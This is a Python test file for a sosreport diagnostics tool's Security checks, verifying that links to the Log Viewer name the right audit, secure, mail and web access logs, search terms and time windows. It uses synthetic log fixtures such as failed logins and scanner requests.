#!/usr/bin/env python3
"""
A Security check's link to the Log Viewer opens the log the check read, not the journal the viewer selects by itself.

THE BUG: "Open the audit log" (SELinux & Audit, A11) opened Log Collection > Log Viewer with the journal selected
and searched it for "type=EXECVE": nothing was found. Two faults: the link named no file, and the term was the raw
record's - the viewer shows an audit record as "[EXECVE] argc=2 a0=...", which is the text its search reads.

THE FIX: every such link is the viewer's cross-link (diagnostics-ui.js diagLogView.applyQuery),
"sources=<names>,else:default[&q=<term>]": the files by the names the viewer lists them under, * for the rotations
("audit/audit.log*"), "else:default" for a report that holds none of them (the viewer's own selection, with a note),
and a term the viewer's search matches (a bare record type).

 1. The grammar: sc.log_query / log_action / log_link.
 2. Every Security action and item link to the Log Viewer is such a link: the audit checks to audit/audit.log*, the
    Logins checks to secure* / auth.log*, the mail log, the web checks to the access logs the scan read.
 3. The planted mock: each link's sources name at least one log the viewer lists, and its term finds lines there
    (the viewer's own filter: any of the comma-separated terms in "host process message", case ignored).
 4. The viewer lists the authentication log, the mail log and the access logs with their rotations, not the
    compressed ones; an access log is read (the common and the combined format, a virtual host first), the level is
    the answer's.
 5. An audit log written with log_format = ENRICHED (the interpreted fields after \\x1d) gives the same results as
    the RAW one: every A check and L6.
 6. A check's detail, the Found table: the column "Logs" after "Read from" holds "Open logs" per log the row was
    read from - only a file the viewer lists (no link for a configuration file or a command's output), named by its
    file for a screen reader, filtered by the term the row's What names (an address, a program, a service, a login
    uid); where What names none, by the row's Name when that is exactly one address or one account's name (L1's
    address, L11's account) - What's term first where both have one; unfiltered for any other Name (free text, a
    path, a program); a group's row (L6) by the group's name, as an account's. Every such filter finds the lines the
    row counts in the planted mock. A row of W1, W2 and of L14's web server names - Read from and Logs - only the
    access logs its client was found in: no link opens a log without a line of the client.
 7. log_viewer.listed_name - what decides that - names exactly the files the viewer lists.
 8. A row that states a time lands on the event (THE BUG: A11's "Open logs" opened the whole audit log and the event
    had to be hunted for): the link carries the window - from / to, to the second, the end exclusive, before the term -
    on the clock the viewer's Timestamp column shows for that log (an audit epoch: the local time of the machine the
    backend runs on, in any zone; a syslog or access-log line: its own clock), and a term that is a field of the
    record (the program, the module, the record type, the address) - never the command line or an argument. A row of
    several runs opens the last one, in the file that holds it, and its title says so. A row without a time keeps
    the search alone.

Needs the backend venv (the parsers import Flask's siblings); run-all.sh picks it up as a .test.py. Every name and
address is made up.
"""
import json
import os
import re
import shutil
import sys
import tempfile
import subprocess
from datetime import datetime, timedelta, timezone
from urllib.parse import unquote

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(REPO, "backend"))
sys.path.insert(0, os.path.join(HERE, "fixtures", "diagnostics-mock"))

import mock_sosreport  # noqa: E402
import mock_sos_security  # noqa: E402
from parsers.sosreport import _seccheck as sc  # noqa: E402
from parsers.sosreport import log_viewer as lv  # noqa: E402
from parsers.sosreport import sec_checks, sec_logins, sec_selinux, sec_web  # noqa: E402

WORK = tempfile.mkdtemp(prefix="diag-sos-security-log-links-")
results = []
QUERY = re.compile(r"^sources=([^&]*)((?:&(?:from|to)=[^&]*)*)(?:&q=(.*))?$")       # the viewer's own reading (diagnostics-ui.js QUERY): the window before the term
AUDIT_CHECKS = ("A2", "A5", "A6", "A7", "A8", "A9", "A11", "A12", "A13", "A14", "A15")


def check(label, ok, detail=""):
    results.append((label, bool(ok)))
    print(("  ok    " if ok else "  FAIL  ") + label + (f": {str(detail)[:1600]}" if detail and not ok else ""))


def split(query):
    """(the sources a link names, whether it falls back to the default, its term) - the viewer's reading of it."""
    m = QUERY.match(query or "")
    if not m:
        return None, False, None
    named = [s.strip() for s in unquote(m.group(1)).split(",") if s.strip()]
    return [s for s in named if not s.startswith("else:")], named[-1:] == ["else:default"], unquote(m.group(3) or "")


def window(query):
    """A link's window as the viewer takes it (setWindow): (from, the last second - To is inclusive, the link's end is
    not), or None for a link without one."""
    m = QUERY.match(query or "")
    opt = dict(kv.split("=", 1) for kv in (m.group(2) if m else "").split("&") if kv)
    if "from" not in opt or "to" not in opt:
        return None
    return datetime.fromisoformat(unquote(opt["from"])), datetime.fromisoformat(unquote(opt["to"])) - timedelta(seconds=1)


def glob(name):
    """A source name as the viewer matches it: * is any run of characters, the rest literal, over the whole name."""
    return re.compile("^" + ".*".join(re.escape(part) for part in name.split("*")) + "$")


def matched(sources, listed):
    return [n for n in listed if any(glob(s).match(n) for s in sources)]


def hits(root, paths, term, win=None):
    """The number of entries of `paths` the viewer's filter keeps for `term`, and the number read - of the whole log,
    or of the window a link opens it at (window())."""
    res = lv.parse_date_range(root, win[0].isoformat() if win else "2026-01-01", win[1].isoformat() if win else "2026-12-31", paths, limit=1000000)
    entries = res.get("log_entries") or []
    terms = [t.strip().lower() for t in term.split(",") if t.strip()]
    text = lambda e: f"{e.get('hostname', '')} {e.get('process', '')} {e.get('message', '')}".lower()   # noqa: E731
    return sum(1 for e in entries if not terms or any(t in text(e) for t in terms)), len(entries)


def enrich(line):
    """An audit record as auditd writes it with log_format = ENRICHED: the record, \\x1d, the interpreted fields in
    upper case (ARCH= SYSCALL= for a system call, the names of every uid and gid field)."""
    if not line.startswith("type="):
        return line
    extra = []
    if line.startswith("type=SYSCALL "):
        call = re.search(r"\bsyscall=(\d+)", line)
        extra += ["ARCH=x86_64"] + ([f"SYSCALL={ {'59': 'execve', '313': 'finit_module', '227': 'clock_settime', '257': 'openat'}.get(call.group(1), 'unknown-syscall(' + call.group(1) + ')')}"] if call else [])
    for field in ("auid", "uid", "gid", "euid", "suid", "fsuid", "egid", "sgid", "fsgid", "ouid", "ogid"):
        found = re.search(r"(?<![\w=])" + field + r"=(\d+)", line)
        if found:
            extra.append(f'{field.upper()}="{ {"0": "root", "1000": "alice", "4294967295": "unset"}.get(found.group(1), "unknown(" + found.group(1) + ")")}"')
    return line + "\x1d" + " ".join(extra) if extra else line


try:
    print("1. the grammar")
    check("1. log_query: the names joined, else:default last, the term after &q=, every value URI-encoded",
          sc.log_query(("audit/audit.log*",), "EXECVE") == "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=EXECVE"
          and sc.log_query(("secure*", "auth.log*"), "Failed password") == "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=Failed%20password"
          and sc.log_query(("maillog",)) == "sources=maillog%2Celse%3Adefault", sc.log_query(("audit/audit.log*",), "EXECVE"))
    check("1. a name is listed once, a name with a comma (the list's separator) is left out; a term with & or = stays one term",
          split(sc.log_query(("a.log", "a.log", "b,c.log"), "key=x&y")) == (["a.log"], True, "key=x&y"), sc.log_query(("a.log", "a.log", "b,c.log"), "key=x&y"))
    check("1. log_source: a report file by the name the viewer lists it under (its path under var/log)",
          sc.log_source("var/log/httpd/access_log") == "httpd/access_log" and sc.log_source("var/log/secure") == "secure" and sc.log_source("sos_strings/x") == "sos_strings/x")
    act = sc.log_action("Open the audit log", sc.AUDIT_LOG, "EXECVE", "the audit log and its rotated files")
    link = sc.log_link("203.0.113.50", ["httpd/access_log"], "203.0.113.50", "the web access logs")["link"]
    check("1. log_action / log_link: the Log Viewer's tab, the query, a title that names the log and the term",
          act == {"label": "Open the audit log", "tab": "log_collection", "sub_tab": "log_viewer", "query": "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=EXECVE", "title": "Log Collection > Log Viewer: the audit log and its rotated files, searched for EXECVE"}
          and link["sub_tab"] == "log_viewer" and link["tab"] == "log_collection" and link["text"] == "203.0.113.50" and link["query"] == "sources=httpd%2Faccess_log%2Celse%3Adefault&q=203.0.113.50", (act, link))

    print("2. every link of a Security check to the Log Viewer names its log")
    acts = sec_checks.actions()
    viewer = {cid: [a for a in al if a.get("sub_tab") == "log_viewer"] for cid, al in acts.items()}
    viewer = {cid: al for cid, al in viewer.items() if al}
    bare = [(cid, a["query"]) for cid, al in viewer.items() for a in al if split(a["query"])[0] is None or not split(a["query"])[1] or not split(a["query"])[0]]
    check("2. no action opens the Log Viewer with a bare term: each is sources=<files>,else:default", not bare and len(viewer) >= 17, bare or sorted(viewer))
    check("2. the audit checks (A2, A5-A9, A11-A15) open audit/audit.log* - the log and its rotations - under 'Open the audit log'",
          all(cid in viewer and [(a["label"], split(a["query"])[0]) for a in viewer[cid]] == [("Open the audit log", ["audit/audit.log*"])] for cid in AUDIT_CHECKS), {c: viewer.get(c) for c in AUDIT_CHECKS})
    terms = {cid: split(viewer[cid][0]["query"])[2] for cid in AUDIT_CHECKS}
    check("2. their terms are bare record types (the viewer shows '[EXECVE] ...': 'type=EXECVE' is in no line it searches)",
          terms == {"A2": "avc", "A5": "ANOM_", "A6": "USER_AUTH,USER_LOGIN", "A7": "CONFIG_CHANGE", "A8": "MAC_STATUS", "A9": "PATH", "A11": "EXECVE", "A12": "KERN_MODULE", "A13": "TIME_", "A14": "key=", "A15": "DAEMON_"}
          and not any("type=" in a["query"] or "type%3D" in a["query"] for al in viewer.values() for a in al), terms)
    by_label = lambda cid: {a["label"]: split(a["query"]) for a in viewer[cid]}   # noqa: E731
    check("2. Logins: L11, L12, L13 open the secure log (auth.log on Debian); L6 the secure log and the audit log; L14 the secure log and the mail log",
          all(by_label(cid)["Open the secure log"][0] == ["secure*", "auth.log*"] for cid in ("L6", "L11", "L12", "L13", "L14"))
          and by_label("L6")["Open the audit log"] == (["audit/audit.log*"], True, "ADD_USER,DEL_USER,USER_MGMT,ADD_GROUP,DEL_GROUP,GRP_MGMT")
          and by_label("L14")["Open the mail log"] == (["maillog*", "mail.log*"], True, "auth failed,authentication failed")
          and [by_label(c)["Open the secure log"][2] for c in ("L11", "L12", "L13", "L14")] == ["Failed password", "Invalid user", "pam_faillock", "authentication failure"], {c: by_label(c) for c in ("L6", "L11", "L12", "L13", "L14")})
    check("2. Web Access Logs: W1 and W2 open the access logs of httpd, apache2, nginx and HAProxy, rotations included",
          all(by_label(cid) == {"Open the access logs": (["httpd*/*access_log*", "apache2/*access.log*", "nginx/*access.log*", "haproxy.log*"], True, "")} for cid in ("W1", "W2")), by_label("W1"))

    print("3. the planted mock: the files are listed and the terms find lines")
    planted = os.path.join(WORK, "planted")
    mock_sosreport.build(planted)
    listing = lv.parse(planted)
    paths = {log["name"]: log["path"] for log in listing["available_logs"]}
    default = [log["name"] for log in listing["available_logs"] if log["type"] == "system"]
    report = []
    for cid in sorted(viewer):
        for a in viewer[cid]:
            sources, _else, term = split(a["query"])
            files = matched(sources, paths)
            n, total = hits(planted, [paths[f] for f in files], term) if files else (0, 0)
            report.append((cid, a["label"], files, term, n, total))
    check("3. every action's sources name a log the viewer lists, none of them the journal", all(files and not set(files) & set(default) for _c, _l, files, _t, _n, _all in report), [(r[0], r[1], r[2]) for r in report if not r[2]])
    check("3. every action's term finds lines in those files with the viewer's own filter (A11: EXECVE in audit/audit.log)",
          all(n > 0 for *_x, n, _all in report) and [(files, n > 0) for cid, _l, files, _t, n, _all in report if cid == "A11"] == [(["audit/audit.log"], True)], [(r[0], r[1], r[3], r[4], r[5]) for r in report])
    audit_path = [paths["audit/audit.log"]]
    check("3. the old terms find nothing where the new ones do: 'type=EXECVE' 0 lines, 'EXECVE' some; the journal holds none of the audit log's records (its one EXECVE is journald's own, of System > Command Line)",
          hits(planted, audit_path, "type=EXECVE")[0] == 0 and hits(planted, audit_path, "EXECVE")[0] > 1 and hits(planted, [paths[default[0]]], "EXECVE")[0] == 1,
          (hits(planted, audit_path, "type=EXECVE"), hits(planted, audit_path, "EXECVE"), hits(planted, [paths[default[0]]], "EXECVE")))
    items = {cid: r for cid, r in ((r["id"], r) for r in sec_web.evaluate(planted))}
    w_links = [i["link"]["link"] for cid in ("W1", "W2") for i in items[cid]["items"]]
    l14 = [i["link"]["link"] for r in sec_logins.evaluate(planted) if r["id"] == "L14" for i in r["items"] if i["link"]]
    read = ["httpd/access_log", "httpd/ssl_access_log", "nginx/access.log"]
    check("3. an item of W1, W2 and of L14 (web) links to the access logs the scan read, searched for the client: each finds that client's lines",
          w_links and l14 and all(split(k["query"])[0] == read and split(k["query"])[1] and split(k["query"])[2] == k["text"] and hits(planted, [paths[f] for f in read], k["text"])[0] > 0 for k in w_links + l14), (w_links + l14)[:3])

    print("4. the viewer lists the logs the links name, and reads an access log")
    check("4. the mock: secure, maillog and the three access logs are listed (they do not end in .log), each once, after the journal",
          all(n in paths for n in ("secure", "maillog", "httpd/access_log", "httpd/ssl_access_log", "nginx/access.log", "audit/audit.log")) and len(paths) == len(listing["available_logs"]) and listing["available_logs"][0]["type"] == "system"
          and "messages" not in paths and "cron" not in paths and "httpd/error_log" not in paths, sorted(paths))
    rot = os.path.join(WORK, "rotated")
    for rel, body in (("version.txt", "sosreport: 4.7.0\n"), ("var/log/secure", "Oct 12 05:00:00 web-01 sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\n"), ("var/log/secure-20261005", "Oct  4 05:00:00 web-01 sshd[1]: x\n"),
                      ("var/log/secure.1", "Oct  3 05:00:00 web-01 sshd[1]: x\n"), ("var/log/secure-20260928.gz", "not text"), ("var/log/maillog-20261005", "Oct  4 05:00:00 web-01 postfix[1]: x\n"), ("var/log/auth.log.1", "Oct  3 05:00:00 web-01 sshd[1]: x\n"),
                      ("var/log/httpd/access_log-20261005", '203.0.113.9 - - [04/Oct/2026:03:05:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n'), ("var/log/httpd/access_log.xz", "not text"), ("var/log/httpd/error_log", "[Mon Oct 12 03:05:00.1 2026] [core:error] x\n"),
                      ("var/log/apache2/other_vhosts_access.log.1", 'shop.example.test:443 203.0.113.9 - - [04/Oct/2026:03:05:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n'), ("var/log/audit/audit.log", "type=EXECVE msg=audit(1791774300.1:1): argc=1 a0=\"id\"\n"),
                      ("var/log/audit/audit.log.1", "type=EXECVE msg=audit(1791774200.1:1): argc=1 a0=\"id\"\n"), ("var/log/audit/audit.log.3", "type=EXECVE msg=audit(1791774100.1:1): argc=1 a0=\"id\"\n"), ("var/log/messages", "Oct 12 05:00:00 web-01 x[1]: x\n"), ("var/log/insecure", "x\n")):
        p = os.path.join(rot, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(body)
    rotated = sorted(log["name"] for log in lv.parse(rot)["available_logs"])
    check("4. rotations are listed (secure-20261005, secure.1, maillog-20261005, access_log-20261005, auth.log.1), compressed ones and other files (messages, error_log, insecure) are not",
          rotated == sorted(["secure", "secure-20261005", "secure.1", "maillog-20261005", "auth.log.1", "httpd/access_log-20261005", "apache2/other_vhosts_access.log.1", "audit/audit.log", "audit/audit.log.1"]), rotated)
    check("4. 'audit/audit.log*' is the log and the rotations the viewer lists; 'secure*' the secure log and its rotations, not 'insecure'",
          sorted(matched(["audit/audit.log*"], rotated)) == ["audit/audit.log", "audit/audit.log.1"] and sorted(matched(["secure*", "auth.log*"], rotated + ["insecure"])) == ["auth.log.1", "secure", "secure-20261005", "secure.1"], matched(["secure*"], rotated))
    acc = os.path.join(rot, "var/log/httpd/access_log")
    with open(acc, "w") as f:
        f.write('203.0.113.9 - - [12/Oct/2026:03:05:00 +0000] "GET / HTTP/1.1" 200 1843 "-" "example-client/1.0"\n'
                '203.0.113.9 - alice [12/Oct/2026:03:05:10 +0200] "POST /login HTTP/1.1" 401 12\n'
                'shop.example.test:443 198.51.100.7 - - [12/Oct/2026:03:06:00 +0000] "GET /x HTTP/1.1" 503 0 "-" "example-client/1.0"\n'
                'a line of the site\'s own format\n'
                '203.0.113.9 - - [99/Foo/2026:03:05:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n')
    parser = lv.get_parser_for_file(acc)
    entries = parser.parse_entries(acc, None, None)
    check("4. an access log is read by its own parser: the combined, the common and the vhost form are entries, other lines are not; the time as written, the level the answer's (200 info, 401 warning, 503 error), the process the server's directory, the message the line",
          type(parser).__name__ == "AccessLogParser" and [(e["line_number"], e["timestamp_obj"], e["severity"], e["process"]) for e in entries] == [(1, "2026-10-12T03:05:00", "info", "httpd"), (2, "2026-10-12T03:05:10", "warning", "httpd"), (3, "2026-10-12T03:06:00", "error", "httpd")]
          and entries[0]["message"].startswith("203.0.113.9 - - [12/Oct/2026:03:05:00 +0000]") and entries[0]["hostname"] == "" and entries[0]["issues"] == [], entries)
    check("4. its date range is its first and last line's; a range leaves the lines outside out; a file another parser takes stays that parser's (audit.log, a journal, secure)",
          parser.extract_date_range(acc)[:2] == (datetime(2026, 10, 12, 3, 5, 0), datetime(2026, 10, 12, 3, 6, 0)) and len(parser.parse_entries(acc, datetime(2026, 10, 12, 3, 5, 5), datetime(2026, 10, 12, 3, 5, 30))) == 1
          and type(lv.get_parser_for_file(os.path.join(rot, "var/log/audit/audit.log"))).__name__ == "AuditLogParser" and type(lv.get_parser_for_file(os.path.join(rot, "var/log/secure"))).__name__ == "JournalctlParser",
          parser.extract_date_range(acc))

    # where the report lies says nothing about its logs: a parent folder (or a temporary directory's random name)
    # that holds a word the parsers know - yum, dnf, nova, heat, rhsm, /containers/ - changes no log's parser
    from parsers import reportfs  # noqa: E402
    named = os.path.join(WORK, "yum-dnf-nova-heat-rhsm", "Containers", "sosreport-nova01-2026-10-13-abcdef")
    shutil.copytree(planted, named, symlinks=True)
    journal = "sos_commands/logs/journalctl_--no-pager"
    kinds = {rel: type(lv.get_parser_for_file(os.path.join(named, rel))).__name__ for rel in (
        "var/log/secure", "var/log/maillog", "var/log/messages", "var/log/httpd/access_log", "var/log/audit/audit.log", journal,
        "var/log/dnf.log", "var/log/rhsm/rhsm.log", "var/log/containers/nova/nova-api.log", "var/log/example-app/app_1.log")}
    plain = {rel: type(lv.get_parser_for_file(os.path.join(planted, rel))).__name__ for rel in kinds}
    sec_named, sec_plain = os.path.join(named, "var/log/secure"), os.path.join(planted, "var/log/secure")
    check("4. a report under folders named yum-dnf-nova-heat-rhsm/Containers, itself named after a host nova01: every log has the parser it has anywhere (the secure and mail logs and the journal the journal's, the access log its own, audit.log the audit parser's; dnf.log, rhsm.log and a nova log theirs - by their path inside the report), and the secure log's entries and date range are the same",
          kinds == plain and kinds["var/log/secure"] == kinds["var/log/maillog"] == kinds["var/log/messages"] == kinds[journal] == kinds["var/log/example-app/app_1.log"] == "JournalctlParser"
          and kinds["var/log/httpd/access_log"] == "AccessLogParser" and kinds["var/log/audit/audit.log"] == "AuditLogParser" and kinds["var/log/dnf.log"] == "DnfLogParser"
          and kinds["var/log/rhsm/rhsm.log"] == "RhsmLogParser" and kinds["var/log/containers/nova/nova-api.log"] == "OpenStackLogParser"
          and lv.extract_date_range(sec_named)[:2] == lv.extract_date_range(sec_plain)[:2] and lv.extract_date_range(sec_named)[0] is not None
          and len(lv.get_parser_for_file(sec_named).parse_entries(sec_named, None, None)) == len(lv.get_parser_for_file(sec_plain).parse_entries(sec_plain, None, None)) > 0, kinds)
    # a directory that is no sosreport (no sos_commands): inside a request's report (reportfs) the path counts from it
    loose = os.path.join(WORK, "dnf-heat", "picked")
    os.makedirs(os.path.join(loose, "logs", "dnf"))
    with reportfs.report(loose):
        scoped = (lv.path_in_report(os.path.join(loose, "logs", "app.log")), type(lv.get_parser_for_file(os.path.join(loose, "logs", "app.log"))).__name__,
                  type(lv.get_parser_for_file(os.path.join(loose, "logs", "dnf", "app.log"))).__name__)
    check("4. without sos_commands the path counts from the report the request entered; with no report at all it is taken as it is",
          scoped == ("/logs/app.log", "JournalctlParser", "DnfLogParser") and lv.path_in_report("/nowhere/dnf/app.log") == "/nowhere/dnf/app.log"
          and type(lv.get_parser_for_file("/nowhere/dnf/app.log")).__name__ == "DnfLogParser", scoped)

    print("5. an ENRICHED audit log")
    enriched = os.path.join(WORK, "enriched")
    shutil.copytree(planted, enriched, symlinks=True)
    audit_log = os.path.join(enriched, "var/log/audit/audit.log")
    with open(audit_log) as f:
        raw = f.read().splitlines()
    with open(audit_log, "w") as f:
        f.write("\n".join(enrich(line) for line in raw) + "\n")
    marked = sum(1 for line in open(audit_log) if "\x1d" in line)

    def judged(root):
        return {r["id"]: json.dumps(r, sort_keys=True, default=str) for mod in (sec_selinux, sec_logins) for r in mod.evaluate(root) if r["id"].startswith("A") or r["id"] == "L6"}
    a, b = judged(planted), judged(enriched)
    differ = [cid for cid in a if a[cid] != b.get(cid)]
    check(f"5. {marked} of {len(raw)} records carry the interpreted fields (SYSCALL=execve AUID=\"alice\" UID=\"root\" ...): A1-A15 and L6 are the same as from the RAW log, to the letter",
          marked > 100 and len(a) == 16 and not differ, [(cid, a[cid][:300], b.get(cid, "")[:300]) for cid in differ[:2]])
    check("5. the viewer reads the ENRICHED log too: the same number of entries; EXECVE finds the EXECVE records and, with them, the system calls the log now names (SYSCALL=execve)",
          hits(enriched, [audit_log], "EXECVE")[0] > hits(planted, audit_path, "EXECVE")[0] > 0 and hits(enriched, [audit_log], "")[1] == hits(planted, audit_path, "")[1], hits(enriched, [audit_log], "EXECVE"))

    print("6. the Found table's Logs column: 'Open logs' per log an item was read from")
    root = sc.report_root(planted)
    by_id = {r["id"]: r for r in sec_checks.evaluate(planted)}
    links_of = lambda v: [c["link"] for c in ((v.get("list") or [v]) if v else [])]   # noqa: E731
    cells = lambda item: links_of(sc.open_logs(item, root))   # noqa: E731
    every = [(cid, i, cells(i)) for cid, r in by_id.items() for i in r["items"]]
    linked = [(cid, i, ls) for cid, i, ls in every if ls]
    check("6. a link is 'Open logs' - no path in its text -, to the Log Viewer, named for a screen reader by the file ('Open logs: var/log/secure'), the file in its title too",
          linked and all(k["text"] == "Open logs" and k["tab"] == "log_collection" and k["sub_tab"] == "log_viewer" and k["aria"].startswith("Open logs: ") and k["aria"][len("Open logs: "):] in k["title"] for _c, _i, ls in linked for k in ls)
          and [k["aria"] for k in cells(by_id["L1"]["items"][0])] == ["Open logs: var/log/secure"], [ls for _c, _i, ls in linked][:2])
    check("6. each link names one file the viewer lists, by the viewer's own name of it (never a pattern), and that is the file the accessible name tells",
          all(len(split(k["query"])[0]) == 1 and split(k["query"])[0][0] in paths and "*" not in split(k["query"])[0][0] and k["aria"] == "Open logs: var/log/" + split(k["query"])[0][0] for _c, _i, ls in linked for k in ls),
          [(c, k["query"]) for c, _i, ls in linked for k in ls][:4])
    with_logs = sorted({cid for cid, _i, _ls in linked}, key=lambda c: (c[0], int(c[1:])))
    check("6. the checks that read a log have it: L1-L3, L6, L9-L12, L14, A2, A5-A9, A11-A15, W1, W2 - and no check of the other pages (SSH, persistence, jobs, firewall, TLS)",
          with_logs == ["A2", "A5", "A6", "A7", "A8", "A9", "A11", "A12", "A13", "A14", "A15", "L1", "L2", "L3", "L6", "L9", "L10", "L11", "L12", "L14", "W1", "W2"], with_logs)
    none = {(cid, i["where"]) for cid, i, ls in every if not ls}
    check("6. no link for what is no log of the viewer: a configuration file, a command's output (ss, rpm -Va, sysctl -a, faillock, auditctl), a file of proc, the cron log the viewer does not list",
          all(k in none for k in (("S1", "etc/ssh/sshd_config.d/01-permitrootlogin.conf"), ("L4", "etc/passwd"), ("P3", "sos_commands/networking/ss_-peaonmi"), ("P11", "sos_commands/rpm/rpm_-Va"), ("P13", "sos_commands/kernel/sysctl_-a"),
                                  ("L13", "sos_commands/pam/faillock"), ("A3", "sos_commands/auditd/auditctl_-s"), ("A15", "sos_commands/auditd/auditctl_-s"), ("S9", "proc/sys/crypto/fips_enabled"), ("J1", "var/log/cron")))
          and not any(w.startswith("var/log/") and w != "var/log/cron" for _c, w in none), sorted(none)[:6])
    both = [k["aria"] for i in by_id["L6"]["items"] if i["where"] == "var/log/secure, var/log/audit/audit.log" for k in cells(i)][:2]
    web = [k["aria"] for k in cells(by_id["W1"]["items"][0])]
    check("6. an item read from several logs has a link per log: L6 the secure log and the audit log",
          both == ["Open logs: var/log/secure", "Open logs: var/log/audit/audit.log"], both)
    w_rows = [(cid, i) for cid in ("W1", "W2", "L14") for i in by_id[cid]["items"] if cid != "L14" or i["kind"] == "web server"]
    check("6. a client's row of W1, W2 and of L14's web server names only the access logs the client was found in - Read from and the links alike: 203.0.113.50 (W1, W2) only var/log/httpd/access_log, L14's client only the TLS log; "
          "the check's note still names every log the scan read",
          web == ["Open logs: var/log/httpd/access_log"] and len(w_rows) >= 5 and all(i["where"] == ", ".join(i["logs"]) and [k["aria"] for k in cells(i)] == ["Open logs: " + f for f in i["logs"]] for _c, i in w_rows)
          and all(i["logs"] == ["var/log/httpd/access_log"] for _c, i in w_rows if i["name"] == "203.0.113.50") and sum(1 for _c, i in w_rows if i["name"] == "203.0.113.50") == 2
          and [i["logs"] for c, i in w_rows if c == "L14"] == [["var/log/httpd/ssl_access_log"]] and all(" and 1 more" in by_id[c]["note"] for c in ("W1", "W2")), [(c, i["name"], i["where"], i["logs"]) for c, i in w_rows])
    w_hits = [(cid, i["name"], split(k["query"])[0][0], split(k["query"])[2], hits(planted, [paths[split(k["query"])[0][0]]], split(k["query"])[2])[0]) for cid, i in w_rows for k in cells(i)]
    check("6. every such link is filtered by the client's address and opens a view with lines: none leads to a log the client made no request to",
          len(w_hits) >= 5 and all(term == name and n > 0 for _c, name, _s, term, n in w_hits), w_hits)

    # a client found in two access logs, a third log it is not in
    two = os.path.join(WORK, "two-logs")
    req = lambda addr, sec, status, agent: f'{addr} - - [12/Oct/2026:03:05:{sec:02d} +0000] "GET /login?n={sec} HTTP/1.1" {status} 12 "-" "{agent}"\n'   # noqa: E731
    for rel, body in (("version.txt", "sosreport: 4.7.0\n"),
                      ("var/log/httpd/access_log", "".join(req("203.0.113.70", n, 401, "sqlmap/1.8#stable (https://sqlmap.example)") for n in range(14))),
                      ("var/log/httpd/ssl_access_log", "".join(req("203.0.113.70", 20 + n, 401, "sqlmap/1.8#stable (https://sqlmap.example)") for n in range(14)) + req("198.51.100.80", 50, 200, "example-client/1.0")),
                      ("var/log/nginx/access.log", "".join(req("198.51.100.80", n, 200, "example-client/1.0") for n in range(5)) + req("198.51.100.81", 9, 200, "sqlmap/1.8#stable (https://sqlmap.example)"))):
        os.makedirs(os.path.dirname(os.path.join(two, rel)), exist_ok=True)
        with open(os.path.join(two, rel), "w") as f:
            f.write(body)
    two_root, two_paths = sc.report_root(two), {log["name"]: log["path"] for log in lv.parse(two)["available_logs"]}
    w1_two = {i["name"]: i for r in sec_web.evaluate(two) if r["id"] == "W1" for i in r["items"]}
    l14_two = [i for r in sec_logins.evaluate(two) if r["id"] == "L14" for i in r["items"] if i["kind"] == "web server"]
    links_two = lambda item: [(k["aria"], split(k["query"])[2], hits(two, [two_paths[split(k["query"])[0][0]]], split(k["query"])[2], window(k["query"]))[0]) for k in links_of(sc.open_logs(item, two_root))]   # noqa: E731
    check("6. a client found in two access logs has two links, each filtered by its address and each with its lines (14 and 14), and Read from names the two; the third log of the scan, which it is not in, has none",
          sorted(w1_two) == ["198.51.100.81", "203.0.113.70"] and w1_two["203.0.113.70"]["where"] == "var/log/httpd/access_log, var/log/httpd/ssl_access_log"
          and links_two(w1_two["203.0.113.70"]) == [("Open logs: var/log/httpd/access_log", "203.0.113.70", 14), ("Open logs: var/log/httpd/ssl_access_log", "203.0.113.70", 14)]
          and links_two(w1_two["198.51.100.81"]) == [("Open logs: var/log/nginx/access.log", "198.51.100.81", 1)], {n: (i["where"], links_two(i)) for n, i in w1_two.items()})
    check("6. L14's web row of that client (28 answers 401 in one minute, over the two logs) has the same two links",
          [i["name"] for i in l14_two] == ["203.0.113.70"] and l14_two[0]["where"] == "var/log/httpd/access_log, var/log/httpd/ssl_access_log"
          and [a for a, _t, _n in links_two(l14_two[0])] == ["Open logs: var/log/httpd/access_log", "Open logs: var/log/httpd/ssl_access_log"] and all(t == "203.0.113.70" and n == 14 for _a, t, n in links_two(l14_two[0])),
          [(i["name"], i["where"], links_two(i)) for i in l14_two])
    check("6. client_files: the scan's files the row's requests were read from, in the scan's order; every file of the scan for a result that recorded none (never an empty list: the row keeps its links)",
          sec_web.client_files({"files": ["b", "a"]}, ["a", "b", "c"]) == ["a", "b"] and sec_web.client_files({}, ["a", "b"]) == ["a", "b"] and sec_web.client_files({"files": []}, ["a"]) == ["a"])

    term_of = lambda cid: sorted({split(k["query"])[2] for i in by_id[cid]["items"] for k in cells(i)})   # noqa: E731
    check("6. the filter is What's term: A6 the address ('40 failed authentications from 203.0.113.99'), A2 and A5 the program ('(the program httpd)'), A7 and A8 the record's login uid ('by the login uid 990' -> auid=990), L14 the service ('40 failed logins to postfix')",
          term_of("A6") == ["203.0.113.99"] and term_of("A2") == ["httpd"] and "example-cgi" in term_of("A5") and term_of("A7") == ["auid=990"] and term_of("A8") == ["auid=990"]
          and [t for t in term_of("L14") if t != "203.0.113.34"] == ["cockpit", "dovecot", "postfix", "vsftpd"], {c: term_of(c) for c in ("A6", "A2", "A5", "A7", "A8", "L14")})
    plain = ("L9", "A14")
    check("6. no filter where neither What nor Name names a term and the check names none - What a count; Name 'root from 203.0.113.99' (L9), a rule key (A14): the link has no &q= (the rows that state a time name their own term: section 8)",
          all(term_of(cid) == [""] for cid in plain) and all("&q=" not in k["query"] for cid, _i, ls in linked if cid in plain for k in ls), {c: term_of(c) for c in plain if term_of(c) != [""]})

    # Name's term, where What names none
    it = lambda name, what="", kind="": sc.item(name, what, kind=kind, where="var/log/secure")   # noqa: E731
    check("6. name_term: a Name that is exactly one address is the term, IPv4 or IPv6, whatever the kind",
          sc.name_term(it("203.0.113.9", kind="Address")) == "203.0.113.9" and sc.name_term(it("2001:db8::7", kind="Client")) == "2001:db8::7" and sc.name_term(it("198.51.100.4")) == "198.51.100.4")
    check("6. name_term: a Name that is exactly one account's name is the term - the kind is Account and the Name one token a user name can be (a machine account's $ too)",
